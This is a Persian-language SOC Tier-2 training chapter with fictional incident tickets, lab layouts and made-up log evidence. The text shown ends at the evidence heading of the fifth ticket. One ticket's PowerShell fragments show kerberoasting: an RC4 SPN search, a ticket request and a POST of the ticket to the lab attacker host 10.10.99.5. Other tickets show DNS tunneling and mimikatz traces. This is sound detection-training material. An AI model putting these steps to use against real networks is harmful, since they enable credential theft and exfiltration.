# L2-11 : ticket‌های حادثه‌ی سطح L2 (T-shoot)

> نسخه‌ها : Windows 11 24H2 (build 26100) و Windows 11 23H2 در محیط مشتری، Windows Server 2022 (build 20348)، Sysmon 15.21 با schema 4.91، Wazuh 4.14.11، Security Onion 2.4.211، Zeek 8.0.x، RITA v5.1.2، Volatility 3 نسخه‌ی 2.28.2، EZ tools 2026.11، MITRE ATT&CK v20.1، NIST SP 800-61r3، PAN-OS 10.2 (ساختگی، از L2-09).
> ‏Web search : انجام شد در 2026-12-13. هر جزئیات وابسته به نسخه که چک شد در بخش «منابع بررسی‌شده» آمده است. هر چه چک نشد در بخش «جزئیات نامطمئن» است.
> همه‌ی نمونه‌ها ساختگی‌اند : alert‌ها، event‌ها، خط‌های log، process tree‌ها، خروجی Zeek و RITA و Volatility، رکوردهای Entra و UAL و لاگ PAN-OS برای آموزش ساخته شده‌اند و از lab زنده یا حادثه‌ی واقعی گرفته نشده‌اند.
> نمونه‌ها در هر ticket با هم سازگارند و با فصل‌های L1-03 تا L2-10 هم‌خوان‌اند. hash‌ها کوتاه شده‌اند.
> هیچ اسکریپت یا rule ای در محیط نگارش اجرا نشده است. قبل از استفاده در lab خودت تست کن.
> زمان‌ها به UTC، با پسوند `Z`. وقت تهران UTC+03:30 است، بدون DST. دفتر دبی مشتری L2-08 روی UTC+04:00 است.
> پیش‌نیاز : L1-03 (lab پایه) و همه‌ی فصل‌های L2-01 تا L2-10.
> فایل‌های همراه در پوشه‌ی `L2-11/` : `L2-11-wazuh-rules.xml`، `L2-11-sigma-rules.yml`، `L2-11-tz-normalize.py`، `L2-11-scoring-sheet.md`.

---

## 1. هدف فصل

این فصل دروازه‌ی L2 است.
دوازده ticket داری که هر کدام یک حادثه‌ی واقعی‌نما است.
هر ticket یک دام دارد : جایی که جواب بدیهی غلط است.
کار تو این است که مثل تحلیل‌گر Tier 2 جلو بروی : evidence را بخوانی، verdict بدهی، scope بگیری، containment پیشنهاد بدهی و detection بعدی را طراحی کنی.
سرفصل (soc-syllabus.md) برای عبور از دروازه‌ی L2 حداقل 80 درصد امتیاز این فصل را می‌خواهد.
در کار واقعی SOC همین شکل را می‌بینی : ticket می‌رسد، اطلاعات ناقص است، یکی از همکاران قبلاً نظر داده، و تو باید تصمیم بگیری.

---

## 2. روش کار با این فصل

### 2.1 قاعده‌ی بازی

‏ticket‌ها از ساده به سخت مرتب شده‌اند.
هر ticket فقط evidence ای را دارد که در آن لحظه در دست تحلیل‌گر بوده است.
اول همه‌ی ticket‌ها را حل کن، بعد پاسخ‌نامه را باز کن.
در بعضی ticket‌ها «یادداشت Tier 1» یا «پیشنهاد همکار» آمده است. این یادداشت‌ها عمداً گاهی غلط‌اند.
‏ticket‌ها تمرین‌های مستقل‌اند. lab بین ticket‌ها به snapshot برگشته است، مگر جایی که صریح گفته شده دو ticket به هم وصل‌اند (T-2121 و T-2122).

### 2.2 چه چیزی برای هر ticket تحویل می‌دهی

این قالب را برای هر ticket پر کن. فایل `L2-11-scoring-sheet.md` همین قالب را با جدول امتیاز دارد.

```text
TICKET      : T-21xx
VERDICT     : true positive | false positive | benign true positive
SEVERITY    : P1 | P2 | P3 | P4  (+ reason)
CONFIDENCE  : high | medium | low  (+ what would change it)
TIMELINE    : 5-12 lines, UTC, each line with its evidence item (E-n)
ATTACK      : technique IDs, ATT&CK v20.1
SCOPE       : hosts, accounts, data; what is still unknown
CONTAIN     : first 3 actions, in order, with who approves
ERADICATE   : root cause fix
DETECTION   : the rule or query that should have caught it
LESSON      : one line, junior vs senior
```

### 2.3 امتیاز

هر ticket 10 امتیاز دارد. جمع 120.
‏verdict درست : 2. timeline و ATT&CK : 2. scope و containment : 3. detection : 2. درس : 1.
عبور : 96 از 120.
‏verdict درست با استدلال غلط نصف امتیاز verdict را می‌گیرد.
جزئیات در `L2-11-scoring-sheet.md`.

### 2.4 ابزارهایی که لازم داری

همه از فصل‌های قبل آمده‌اند. این فصل ابزار تازه نصب نمی‌کند.

| ابزار | از کدام فصل | کجا |
|---|---|---|
| ‏Wazuh dashboard و indexer | L1-03 | 10.10.10.50 |
| ‏Security Onion (Zeek، Suricata، PCAP) | L1-03 | 10.10.10.60 |
| ‏EZ tools و Timeline Explorer | L2-02 | ‏WS02، یا WS01 وقتی WS02 موضوع پرونده است |
| ‏Volatility 3 نسخه‌ی 2.28.2 | L2-03 | SRV-LNX01 |
| ‏live response لینوکس و YARA وب‌شل | L2-04 | ‏ISO ابزار |
| ‏ANL01 با Zeek، RITA، nfdump | L2-05 | 10.10.10.40 |
| ‏rule‌های AD و CDB list‌ها | L2-06 | Wazuh |
| ‏MAL-NET، REMnux، FLARE-VM | L2-07 | ‏vmbr3 |
| ‏replay لاگ cloud و rule‌های L2-08 | L2-08 | SRV-LNX01 |
| ‏Greenbone و لیست KEV | L2-09 | SRV-LNX01 |
| قالب گزارش و timeline | L2-10 | – |
| نرمال‌سازی منطقه‌ی زمانی | این فصل | `L2-11-tz-normalize.py` |

---

## 3. محیط‌ها

### 3.1 ‏lab ‏corp.internal

همان lab فصل L1-03 است، با افزوده‌های L2-01 تا L2-10.

| نام | نقش | آدرس | ‏agent |
|---|---|---|---|
| DC01 | ‏AD DS، DNS، PDC | 10.10.10.10 | 001 |
| EX01 | ‏Exchange Server SE (از L1-04) | 10.10.10.15 | 005 |
| WS01 | کلاینت، کاربر m.ahmadi | 10.10.10.21 | 002 |
| WS02 | کلاینت، کاربر s.rahimi | 10.10.10.22 | 004 |
| SRV-LNX01 | سرور لینوکس و ایستگاه تحلیل | 10.10.10.30 | 003 |
| ANL01 | ‏Zeek، RITA، nfcapd (از L2-05) | 10.10.10.40 | ‏006 (اختیاری) |
| wazuh | ‏SIEM | 10.10.10.50 | 000 |
| so01 | ‏Security Onion | 10.10.10.60 | – |
| MikroTik | ‏router داخلی | ‏10.10.10.1، 10.10.99.1 | – |
| Kali | مهاجم | 10.10.99.5 | – |

افراد ثابت : ‏s.karimi تحلیل‌گر Tier 1، ‏b.tehrani تحلیل‌گر Tier 2 و incident lead، ‏t0.admin عملیات IT، ‏it.admin حساب مشترک helpdesk.
تو در همه‌ی ticket‌ها نقش Tier 2 را داری که escalation را می‌گیرد.

افزوده‌های این فصل به lab (فرض این فصل) :

| افزوده | ticket | توضیح |
|---|---|---|
| ‏SYNC01، 10.10.10.12، agent 007 | T-2117 | ‏Windows Server 2022 با Microsoft Entra Connect Sync نسخه‌ی 2.5.x و password hash sync. L2-08 گفته بود هویت hybrid است. این‌جا میزبانش را نام‌گذاری می‌کنیم. چون tenant واقعی نداریم (L2-08)، این host در lab فقط با یک حساب جایگزین شبیه‌سازی می‌شود. |
| حساب ‏svc-report | T-2113 | ‏SPN ‏`HTTP/reports.corp.internal`، ساخته‌شده در 2027-03-01 برای یک اپ گزارش‌گیری روی SRV-LNX01 |
| ‏agent 008 | T-2120 | ‏agent تازه‌ی WS02 بعد از reimage |
| ‏delegation ‏`t.upd-metrics.test` | T-2114 | مثل `l205lab.test` در L2-05، با glue به 10.10.99.5 |

### 3.2 مشتری B

همان شرکت تولیدی فصل L2-09 است، با همان فهرست دارایی (`L2-09/L2-09-client-b-assets.csv`).
فرض این فصل : بعد از پروژه‌ی vulnerability management، از 2027-03-05 با تغییر CHG-2027-019 پایش محدود را راه انداختی.

| جزء | مقدار |
|---|---|
| دامنه‌ی AD | ‏`clientb.internal` (نام دامنه در L2-09 نیامده بود. این فرض این فصل است) |
| ‏B-SIEM1 | ‏Wazuh 4.14.11، ‏10.20.20.40، زمان UTC |
| ‏B-NSM1 | ‏Zeek 8.0 و RITA v5.1.2 روی SPAN سوییچ B-SW1، شامل VLAN سرورها، DMZ و کاربران. ‏10.20.20.41 |
| ‏agent‌ها | ‏B-DC1، B-DC2، B-FS1، B-ERP1، B-WEB1، B-PROXY1، و pilot ایستگاه‌های B-WS031 تا B-WS040 |
| ‏Sysmon | روی همه‌ی hostهای ویندوزی دارای agent، با همان پیکربندی sysmon-modular فصل L1-03 |
| ‏B-FW-EDGE | ‏PAN-OS 10.2، پورتال و gateway ‏GlobalProtect روی 203.0.113.10:443. ‏traffic log و GlobalProtect log با syslog به B-SIEM1 |
| ‏pool ‏GlobalProtect | 10.20.200.0/24 (فرض این فصل) |
| تیم‌های مشتری | ‏ADM-W برای ویندوز، ADM-N برای شبکه و لینوکس (از L2-09) |

نکته‌ی محرمانگی : هر چه از مشتری B در این فصل می‌بینی، در کار واقعی داده‌ی محرمانه‌ی مشتری است. خروجی‌ها را فقط در پوشه‌ی پرونده‌ی رمزشده نگه دار.

### 3.3 مشتری C

یک دفتر حسابداری 40 نفره در تهران. فقط در T-2112 می‌آید.

| جزء | مقدار |
|---|---|
| دامنه | `clientc.internal` |
| ‏C-RTR01 | ‏MikroTik ‏RouterOS 7.x، لبه‌ی اینترنت و VPN از نوع L2TP/IPsec، IP عمومی 203.0.113.5، ‏time zone ‏`Asia/Tehran` |
| ‏pool ‏VPN | 172.16.60.0/24 |
| ‏C-DC01 | 10.30.0.10 |
| ‏C-FS01 | ‏Windows Server 2019، ‏10.30.0.20، time zone ‏(UTC+03:30) Tehran |
| کلاینت‌ها | ‏C-PC01 تا C-PC40، ‏10.30.1.x. کاربر r.ghasemi روی C-PC14، کاربر k.amini روی C-PC15 |
| ‏SIEM | ‏Wazuh مدیریت‌شده توسط تو، روی VM ابری با زمان UTC. ‏agent روی C-DC01 و C-FS01. syslog از C-RTR01 |
| سیستم کارت ورود | خروجی CSV به وقت محلی |

### 3.4 ‏tenant ‏corp.example

همان tenant فصل L2-08 است : ایمیل `corp.example`، هویت hybrid، لایسنس Entra ID P1، دفتر دبی.
در lab واقعی tenant نداریم. داده‌ها مثل L2-08 با replay روی SRV-LNX01 تمرین می‌شوند.
فرض این فصل : ingestion لاگ UAL به Wazuh برای این مشتری از 2027-03-14 شروع شد. قبل از آن فقط export دستی از Purview داری.

### 3.5 ‏topology

```mermaid
flowchart LR
  subgraph LAB["lab corp.internal : 10.10.10.0/24"]
    DC01["DC01 10.10.10.10"]
    SYNC01["SYNC01 10.10.10.12<br/>(فرض این فصل)"]
    WS01["WS01 10.10.10.21"]
    WS02["WS02 10.10.10.22"]
    LNX["SRV-LNX01 10.10.10.30"]
    ANL["ANL01 10.10.10.40"]
    WZ["wazuh 10.10.10.50"]
    SO["so01 10.10.10.60"]
  end
  MT["MikroTik 10.10.10.1 / 10.10.99.1"] --- LAB
  MT --- KALI["Kali 10.10.99.5"]
  LAB -. "SPAN" .-> SO
  subgraph B["مشتری B"]
    FWB["B-FW-EDGE<br/>GlobalProtect 203.0.113.10"]
    PRX["B-PROXY1 10.20.30.5"]
    WEB["B-WEB1 10.20.30.20"]
    SRV["B-DC1، B-FS1، B-ERP1"]
    WSB["B-WS034 10.20.100.34"]
    NSM["B-NSM1 و B-SIEM1"]
  end
  INET(("اینترنت")) --- FWB
  FWB --- PRX --- WEB
  FWB --- SRV
  FWB --- WSB
  SRV -. "SPAN" .-> NSM
```

---

## 4. ticket‌ها

### T-2111 : «mimikatz روی WS01 اجرا شده»

سطح : 1 از 5. فصل‌های مرتبط : L2-02، L2-07.
تاریخ : دوشنبه 2027-03-08.

**شکایت یا alert**

‏s.karimi در 2027-03-08 ساعت 18:05Z این escalation را فرستاده است :

```text
ESCALATION  T-2111  2027-03-08 18:05Z  from s.karimi
WS01: Defender caught HackTool mimikatz at 09:14Z (quarantined).
I asked for a triage collection after the 17:30Z reboot.
AppCompatCacheParser shows mimikatz.exe with Executed = Yes.
Timestamp 2022-09-19 14:33:06 -> mimikatz ran on this box back in 2022.
This means a long-term compromise. Suggest P1 and full rebuild of WS01.
```

**محیط**

‏WS01، Windows 11 24H2 build 26100، کاربر روزمره m.ahmadi.
‏Prefetch روی کلاینت‌های lab روشن است (L2-02).
کانال `Microsoft-Windows-Windows Defender/Operational` برای این تمرین به گروه `windows` اضافه شده است. ID rule های built-in Wazuh برای Defender را در manager خودت چک کن.
‏triage با `L2-02-Collect-WinTriage.ps1` در 17:52Z گرفته شده و با `L2-02-Invoke-EZParse.ps1` پارس شده است.

‏**evidence داده‌شده**

‏E1 : Defender، event 1116 و 1117.

```text
2027-03-08T09:14:22.512Z  WS01  Microsoft-Windows-Windows Defender/Operational  EventID 1116
  Threat Name   : HackTool:Win64/Mimikatz
  Severity      : High
  Category      : Tool
  Path          : file:_C:\Users\it.admin\Downloads\PwRecoveryKit_v3\x64\mimikatz.exe
  Detection Origin : Local machine
  Detection User   : CORP\it.admin
  Process Name     : C:\Windows\explorer.exe
2027-03-08T09:14:25.031Z  WS01  EventID 1117
  Action        : Quarantine
  Path          : file:_C:\Users\it.admin\Downloads\PwRecoveryKit_v3\x64\mimikatz.exe
```

‏E2 : خروجی AppCompatCacheParser (ستون‌های مهم).

```text
ControlSet,CacheEntryPosition,Path,LastModifiedTimeUTC,Executed,Duplicate,SourceFile
1,2,C:\Users\it.admin\Downloads\PwRecoveryKit_v3\PwRecoveryKit.exe,2026-11-02 08:10:44,Yes,False,SYSTEM
1,3,C:\Users\it.admin\Downloads\PwRecoveryKit_v3\x64\mimikatz.exe,2022-09-19 14:33:06,Yes,False,SYSTEM
1,4,C:\Users\it.admin\Downloads\PwRecoveryKit_v3\Win32\mimikatz.exe,2022-09-19 14:33:02,No,False,SYSTEM
```

‏E3 : فهرست Prefetch بعد از PECmd، فیلتر روی پوشه‌ی دانلود.

```text
SourceFilename                         ExecutableName      RunCount  LastRun
PWRECOVERYKIT.EXE-6B0D21E4.pf          PWRECOVERYKIT.EXE   1         2027-03-08 09:15:40
(no MIMIKATZ.EXE-*.pf)
```

‏E4 : Amcache (`InventoryApplicationFile`).

```text
Name               Path (lowercase in hive)                                         SHA1          Publisher            Version  FileKeyLastWriteTimestamp
pwrecoverykit.exe  c:\users\it.admin\downloads\pwrecoverykit_v3\pwrecoverykit.exe    a41c07e9...   PwTools Software     3.2.0    2027-03-08 09:15:41
(no entry for mimikatz.exe)
```

‏E5 : Sysmon روی WS01، جست‌وجو در Wazuh برای همان پوشه، 09:00 تا 10:00.

```text
09:12:51Z  EID 11  explorer.exe -> C:\Users\it.admin\Downloads\PwRecoveryKit_v3.zip (crdownload renamed by msedge.exe)
09:13:58Z  EID 11  explorer.exe -> ...\PwRecoveryKit_v3\PwRecoveryKit.exe
09:13:58Z  EID 11  explorer.exe -> ...\PwRecoveryKit_v3\x64\mimikatz.exe
09:13:58Z  EID 11  explorer.exe -> ...\PwRecoveryKit_v3\Win32\mimikatz.exe
09:15:40Z  EID 1   Image ...\PwRecoveryKit_v3\PwRecoveryKit.exe  Parent C:\Windows\explorer.exe  User CORP\it.admin  PID 8124
09:31:12Z  EID 5   PwRecoveryKit.exe PID 8124 terminated
EID 1 with OriginalFileName mimikatz.exe : 0 hits (whole day)
EID 3 from PID 8124 : 0 hits
EID 1 with ParentProcessId 8124 : 0 hits
```

‏E6 : BAM برای SID حساب it.admin (`...-1151`).

```text
\Device\HarddiskVolume3\Users\it.admin\Downloads\PwRecoveryKit_v3\PwRecoveryKit.exe   2027-03-08 09:31:13
(no mimikatz entry)
```

‏E7 : یادداشت helpdesk، ticket HD-5470، ثبت‌شده توسط it.admin در 09:05Z.

```text
User m.ahmadi forgot the password of a local Excel file (budget_2027.xlsx).
Downloaded a password recovery kit from a forum. Recovered it. Done.
```

‏E8 : رویدادهای سیستم.

```text
2027-03-08T17:30:02Z  Kernel-General 13  shutdown
2027-03-08T17:41:19Z  Kernel-General 12  boot
```

**چه چیزی تحویل بدهی**

1. آیا mimikatz اجرا شده است؟ برای جوابت دست‌کم دو mechanism مستقل بیاور.
2. تاریخ 2022-09-19 در E2 چه معنایی دارد؟
3. چه چیزی واقعاً اجرا شده و درباره‌اش چه می‌دانی؟
4. ‏verdict، severity و اقدام بعدی.

---

### T-2112 : «فایل‌های Finance را همکار پاک کرده است»

سطح : 2 از 5. فصل‌های مرتبط : L2-01، L2-02، L2-10.
تاریخ : سه‌شنبه 2027-03-09.

**شکایت یا alert**

مدیر مالی مشتری C، ‏f.najafi، در 2027-03-09 ساعت 10:00 به وقت تهران زنگ زده است.
پوشه‌ی `\\C-FS01\Finance\1405\Esfand` دیروز صبح خالی شده است. حدود 1,240 فایل.
پوشه از backup شبانه برگشته است. سؤال مشتری : «کار کی بود؟»
همکار junior تو یک timeline ساخته و پیش‌نویس گزارش را آماده کرده است.

**محیط**

مشتری C، بخش 3.3.
ممیزی File System روی C-FS01 روشن است (4663 و 4660).
‏C-RTR01 ‏log‌ها را با زمان محلی و بدون سال و منطقه‌ی زمانی می‌فرستد.
لپ‌تاپ همکار junior روی وقت تهران است.

‏**evidence داده‌شده**

‏E1 : پیش‌نویس timeline همکار junior.

```text
DRAFT TIMELINE  (prepared by junior analyst)
07:05  badge     k.amini enters the office (desk next to r.ghasemi, C-PC14)
07:12  Wazuh     deletes start on C-FS01 by r.ghasemi
07:19  Wazuh     deletes end (1,243 objects)
10:38  C-RTR01   r.ghasemi connects to VPN
10:42  EvtViewer C-FS01 shows 4663 at 10:42 -> server clock is probably 3.5 h off, trust Wazuh
CONCLUSION: deletion happened on-site, ~3.5 h before r.ghasemi connected from home.
r.ghasemi says she was at home. Someone on-site used her account.
k.amini was the only person near C-PC14 at 07:05-07:19.
RECOMMEND: escalate to HR, suspend k.amini's account.
```

‏E2 : یک alert از Wazuh، خام JSON از indexer (خلاصه).

```json
{"timestamp":"2027-03-08T07:12:41.118+0000",
 "agent":{"id":"011","name":"C-FS01"},
 "data":{"win":{"system":{"eventID":"4663","systemTime":"2027-03-08T07:12:40.9921045Z",
   "computer":"C-FS01.clientc.internal"},
  "eventdata":{"subjectUserName":"r.ghasemi","subjectLogonId":"0x3a7f21c",
   "objectName":"D:\\Shares\\Finance\\1405\\Esfand\\Invoices_Q4.xlsx",
   "accessMask":"0x10000","processName":"System"}}}}
```

‏E3 : عکس صفحه‌ای که همکار junior از Wazuh dashboard گرفته است (رونویسی).

```text
Mar 8, 2027 @ 10:42:40.992   C-FS01   4663   r.ghasemi   D:\Shares\Finance\1405\Esfand\Invoices_Q4.xlsx
```

‏E4 : خروجی «Save All Events As CSV» از Event Viewer روی C-FS01 (یک ردیف).

```text
Level,Date and Time,Source,Event ID,Task Category
Information,3/8/2027 10:42:40 AM,Microsoft-Windows-Security-Auditing,4663,File System
```

‏E5 : همان C-FS01، event 4624 که logon ID آن با E2 یکی است.

```text
2027-03-08T07:09:31.204Z  4624  LogonType 3  TargetUserName r.ghasemi  TargetLogonId 0x3a7f21c
  AuthenticationPackageName NTLM  LmPackageName NTLM V2  WorkstationName DESKTOP-8HQ2T1
  IpAddress 172.16.60.15  IpPort 50211
```

‏E6 : syslog از C-RTR01، همان‌طور که روی Wazuh رسیده است.

```text
Mar  8 10:21:14 C-RTR01 l2tp,ppp,info,account authentication failed for user a.rostami
Mar  8 10:21:16 C-RTR01 l2tp,ppp,info,account authentication failed for user f.najafi
... (14 different usernames between 10:21:02 and 10:28:40, all failed)
Mar  8 10:37:58 C-RTR01 ipsec,info respond new phase 1: 203.0.113.5[500]<=>198.51.100.87[500]
Mar  8 10:38:05 C-RTR01 l2tp,ppp,info,account r.ghasemi logged in, 172.16.60.15
Mar  8 10:51:12 C-RTR01 l2tp,ppp,info,account r.ghasemi logged out, 172.16.60.15
```

‏E7 : خروجی سیستم کارت ورود، 2027-03-08، به وقت محلی.

```text
date,time,badge,name,door
2027-03-08,07:05:12,1015,k.amini,main
2027-03-08,07:41:50,1003,f.najafi,main
(no entry for r.ghasemi)
```

‏E8 : یادداشت تماس با r.ghasemi.

```text
"I was home all day on the 8th. I did not use VPN that day. My home ISP is a local provider."
Her PC C-PC14 was powered off on 03-08 (no 4624 on C-DC01 from 10.30.1.14 that day).
```

**چه چیزی تحویل بدهی**

1. ‏timeline درست را به UTC بنویس.
2. اشتباه همکار junior را دقیق نام ببر. چند منطقه‌ی زمانی در evidence هست؟
3. چه کسی یا چه چیزی فایل‌ها را پاک کرد؟ با چه اطمینانی؟
4. چه چیزی را باید فوراً به مشتری بگویی و چه چیزی را نه؟

---

### T-2113 : «یک ticket ‏RC4 برای svc-report»

سطح : 2 از 5. فصل‌های مرتبط : L2-06، L2-01.
تاریخ : چهارشنبه 2027-03-10.

**شکایت یا alert**

```text
ALERT  rule 100300 (level 12)  2027-03-10T13:47:23.006Z  agent 001 DC01
Kerberos service ticket with RC4 (0x17) for a user account: svc-report
requested by s.rahimi@CORP.INTERNAL from ::ffff:10.10.10.22
```

یادداشت Tier 1 :

```text
s.karimi 13:55Z: svc-report is the new reporting app account. The vendor guide says RC4 only,
so 0x17 is expected for this account. One ticket only, rule 100302 (8 in 120 s) did not fire.
s.rahimi is in Finance and is a user of the reporting app.
Proposal: FP, add svc-report as an exception to rule 100300.
```

**محیط**

‏lab، بخش 3.1. ‏DC01 با به‌روزرسانی‌های 2026 که RC4 را برای حساب‌های بدون تنظیم صریح از پیش‌فرض KDC حذف کرده‌اند (L2-06).
حساب svc-report : ‏SPN ‏`HTTP/reports.corp.internal`، اپ روی SRV-LNX01 پورت 443.
‏PowerShell Operational (4104) از WS02 جمع می‌شود.

‏**evidence داده‌شده**

‏E1 : event 4769 روی DC01.

```text
2027-03-10T13:47:22.418Z  DC01  4769
  TargetUserName        s.rahimi@CORP.INTERNAL
  ServiceName           svc-report
  TicketOptions         0x40810000
  TicketEncryptionType  0x17
  IpAddress             ::ffff:10.10.10.22
  IpPort                51733
  Status                0x0
```

‏E2 : ویژگی‌های حساب، از `Get-ADUser svc-report -Properties *` روی DC01.

```text
SamAccountName                   : svc-report
servicePrincipalName             : {HTTP/reports.corp.internal}
msDS-SupportedEncryptionTypes    : 4
PasswordLastSet                  : 3/1/2027 9:20:11 AM
whenCreated                      : 3/1/2027 9:20:11 AM
MemberOf                         : {CN=Report-Readers,OU=Groups,DC=corp,DC=internal}
```

‏E3 : همه‌ی 4769 ها برای svc-report در هفت روز گذشته.

```text
2027-03-03T10:02:15Z  m.ahmadi@CORP.INTERNAL  ::ffff:10.10.10.21  0x17
2027-03-04T09:11:40Z  m.ahmadi@CORP.INTERNAL  ::ffff:10.10.10.21  0x17
2027-03-08T14:20:03Z  m.ahmadi@CORP.INTERNAL  ::ffff:10.10.10.21  0x17
2027-03-10T13:47:22Z  s.rahimi@CORP.INTERNAL  ::ffff:10.10.10.22  0x17
```

‏E4 : Zeek conn روی so01، مقصد 10.10.10.30:443.

```text
2027-03-03T10:02:16Z  10.10.10.21 -> 10.10.10.30:443  SF  duration 41.2
2027-03-04T09:11:41Z  10.10.10.21 -> 10.10.10.30:443  SF  duration 118.7
2027-03-08T14:20:04Z  10.10.10.21 -> 10.10.10.30:443  SF  duration 63.0
(no connection from 10.10.10.22 to 10.10.10.30:443 between 2027-03-10 13:00Z and 14:30Z)
```

‏E5 : Sysmon روی WS02.

```text
13:31:07Z  EID 1  wscript.exe PID 6644
   CommandLine "C:\Windows\System32\WScript.exe" "C:\Users\s.rahimi\AppData\Local\Temp\Temp1_Payroll_March_2027.zip\Payroll_March_2027.js"
   Parent C:\Windows\explorer.exe PID 4388  User CORP\s.rahimi
13:31:09Z  EID 1  powershell.exe PID 7020  Parent wscript.exe PID 6644
   CommandLine powershell.exe -nop -w hidden -ep bypass -f C:\Users\s.rahimi\AppData\Local\Temp\rpt.ps1
```

‏E6 : PowerShell 4104 روی WS02 (تکه‌هایی از ScriptBlockText).

```text
13:46:58Z  $s=[adsisearcher]'(&(samAccountType=805306368)(servicePrincipalName=*)(msDS-SupportedEncryptionTypes:1.2.840.113556.1.4.803:=4))'
13:46:58Z  $s.FindAll() | % { $_.Properties.serviceprincipalname }
13:47:21Z  Add-Type -AssemblyName System.IdentityModel
13:47:21Z  New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList 'HTTP/reports.corp.internal'
13:47:24Z  ...GetRequest() ... [Convert]::ToBase64String(...) ... Invoke-WebRequest -Uri http://10.10.99.5:8080/r -Method POST ...
```

‏E7 : Zeek http روی so01.

```text
2027-03-10T13:47:25.102Z  10.10.10.22:51740 -> 10.10.99.5:8080  POST /r  request_body_len 2418  status 200
```

‏E8 : حساب honeytoken فصل L2-06، ‏`svc-backup-old`، در همین بازه هیچ 4769 ای ندارد.

**چه چیزی تحویل بدهی**

1. آیا 0x17 در این پرونده چیزی را ثابت می‌کند؟ چرا؟
2. ‏verdict و استدلال.
3. چرا honeytoken صدا نداد؟
4. ‏containment به ترتیب. چه چیزی در یک ساعت اول حیاتی است؟
5. پیشنهاد استثنا در rule ‏100300 را چطور جواب می‌دهی؟

---

### T-2114 : «DC01 با یک name server بیرونی حرف می‌زند»

سطح : 2 از 5. فصل‌های مرتبط : L2-05، L2-02.
تاریخ : پنج‌شنبه 2027-03-11.

**شکایت یا alert**

‏hunt هفتگی DNS روی ANL01 این جدول را داده است.
‏Suricata ‏SID ‏1130050 (برچسب hex طولانی) و 1130051 (resolver برچسب hex را بیرون می‌فرستد) در این بازه هیچ alert ای نداده‌اند.

یادداشت Tier 1 :

```text
s.karimi 08:40Z: top unusual domain is upd-metrics.test and the top client is DC01 itself,
talking to 10.10.99.5 on 53/udp. Suricata DNS tunnel rules are silent, so it is not tunneling,
but a DC talking to an external NS is scary. Proposal: isolate DC01 now, P1.
```

**محیط**

‏lab، بخش 3.1. ‏DC01 تنها resolver داخلی است.
‏delegation ‏`t.upd-metrics.test` با glue به 10.10.99.5 (بخش 3.1).
‏DNS debug logging روی DC01 خاموش است (پیش‌فرض).

‏**evidence داده‌شده**

‏E1 : جمع‌بندی hunt روی Zeek ‏dns.log، بازه‌ی 2027-03-10 08:00Z تا 2027-03-11 08:00Z.

```text
registered_domain   unique_subdomains  queries  qtypes     top_client_by_queries
in-addr.arpa        1,904              6,233    PTR        10.10.10.10
upd-metrics.test    4,812              4,861    NULL,TXT   10.10.10.10
corp.internal       212                98,440   A,SRV,AAAA (many)
```

‏E2 : نمونه‌ی خط‌های Zeek ‏dns.log برای upd-metrics.test (هر دو leg دیده می‌شوند، چون SPAN همه‌ی LAN را می‌بیند).

```text
ts                        id.orig_h    id.orig_p  id.resp_h    query                                                                   qtype_name  rcode_name
2027-03-11T02:10:04.211Z  10.10.10.21  58211      10.10.10.10  gezdgnbvgy3tqojqmfrggzdfmzthc2lknnwg2y3pnzxxk4tfnvsxg.0a1f.t.upd-metrics.test  NULL  NOERROR
2027-03-11T02:10:04.214Z  10.10.10.10  61002      10.10.99.5   gezdgnbvgy3tqojqmfrggzdfmzthc2lknnwg2y3pnzxxk4tfnvsxg.0a1f.t.upd-metrics.test  NULL  NOERROR
2027-03-11T02:10:05.102Z  10.10.10.21  58211      10.10.10.10  mfzwizltoqqgc3tejbqws4tfmvzgk3tfmzxw4ltpojtq.0a20.t.upd-metrics.test          NULL  NOERROR
```

‏E3 : آمار همان دامنه.

```text
first query     2027-03-10T02:09:12Z    last query  2027-03-11T03:41:55Z
label alphabet  a-z, 2-7 only           mean first-label length 49
orig clients    10.10.10.21 -> 10.10.10.10 (4,861) ; 10.10.10.10 -> 10.10.99.5 (4,861)
query payload   ~154 KB total            answer payload ~1.03 MB total (NULL records, mean 212 B)
bursts          2027-03-10 02:09-02:40Z, 2027-03-11 02:10-03:41Z, ~1 query per 0.9 s
```

‏E4 : Sysmon روی WS01 (کوئری مستقیم روی host).

```text
EID 22 with QueryName *upd-metrics.test : 0 events
EID 3  Protocol udp, DestinationIp 10.10.10.10, DestinationPort 53, Image != svchost.exe (7 days):
   C:\Users\m.ahmadi\AppData\Local\SyncAgent\syncagent.exe   4,861 events
EID 1  2027-03-10T02:08:44Z  Image C:\Users\m.ahmadi\AppData\Local\SyncAgent\syncagent.exe
       Parent C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe  User CORP\m.ahmadi
EID 13 2027-03-10T02:08:46Z  HKU\...-1142\Software\Microsoft\Windows\CurrentVersion\Run\SyncAgent
       Details C:\Users\m.ahmadi\AppData\Local\SyncAgent\syncagent.exe
```

‏E5 : در Wazuh، rule ‏102711 (L2-07، Run key به مسیر قابل‌نوشتن کاربر، level 8) در 2027-03-10T02:08:47Z برای WS01 ثبت شده و هیچ‌کس آن را باز نکرده است.

**چه چیزی تحویل بدهی**

1. آیا DC01 به خطر افتاده است؟
2. آیا این tunneling است؟ چرا Suricata ساکت ماند؟
3. منبع واقعی کیست و از کجا مطمئنی؟
4. حجم داده در هر جهت و معنایش.
5. ‏containment، و detection ای که باید جواب می‌داد.

---

### T-2115 : «فایل PHP تازه در پوشه‌ی رزومه‌ها»

سطح : 3 از 5. فصل‌های مرتبط : L2-04، L2-05، L2-01.
تاریخ : شنبه 2027-03-13.

**شکایت یا alert**

```text
ALERT  rule 102410 (level 12)  2027-03-13T05:03:41.220Z  B-SIEM1  agent B-WEB1
FIM: new script file under /var/www
path  /var/www/site/uploads/cv/cv_2027_0313.php   event added   size 1312
uname www-data   perm rw-r--r--   sha256 4be19c0d...
```

پیشنهاد همکار (05:31Z) :

```text
The attacker IP in the B-WEB1 nginx log is 10.20.30.5. I will block 10.20.30.5 on B-FW-EDGE
and delete the php file. Then we close the ticket as contained.
```

**محیط**

مشتری B، بخش 3.2.
‏B-WEB1 ‏(10.20.30.20) : Ubuntu 22.04، nginx با php-fpm 8.1، ریشه‌ی سایت `/var/www/site`. سایت شرکت `www.clientb.example` (نام دامنه فرض این فصل است).
‏B-PROXY1 ‏(10.20.30.5) : ‏reverse proxy با nginx، تنها مسیر انتشار سایت روی 203.0.113.25:443.
فرم «همکاری با ما» در `/careers/apply.php` رزومه می‌گیرد.
روی B-WEB1 ‏auditd نصب نیست. ‏FIM ‏Wazuh روی `/var/www` در حالت realtime است.

‏**evidence داده‌شده**

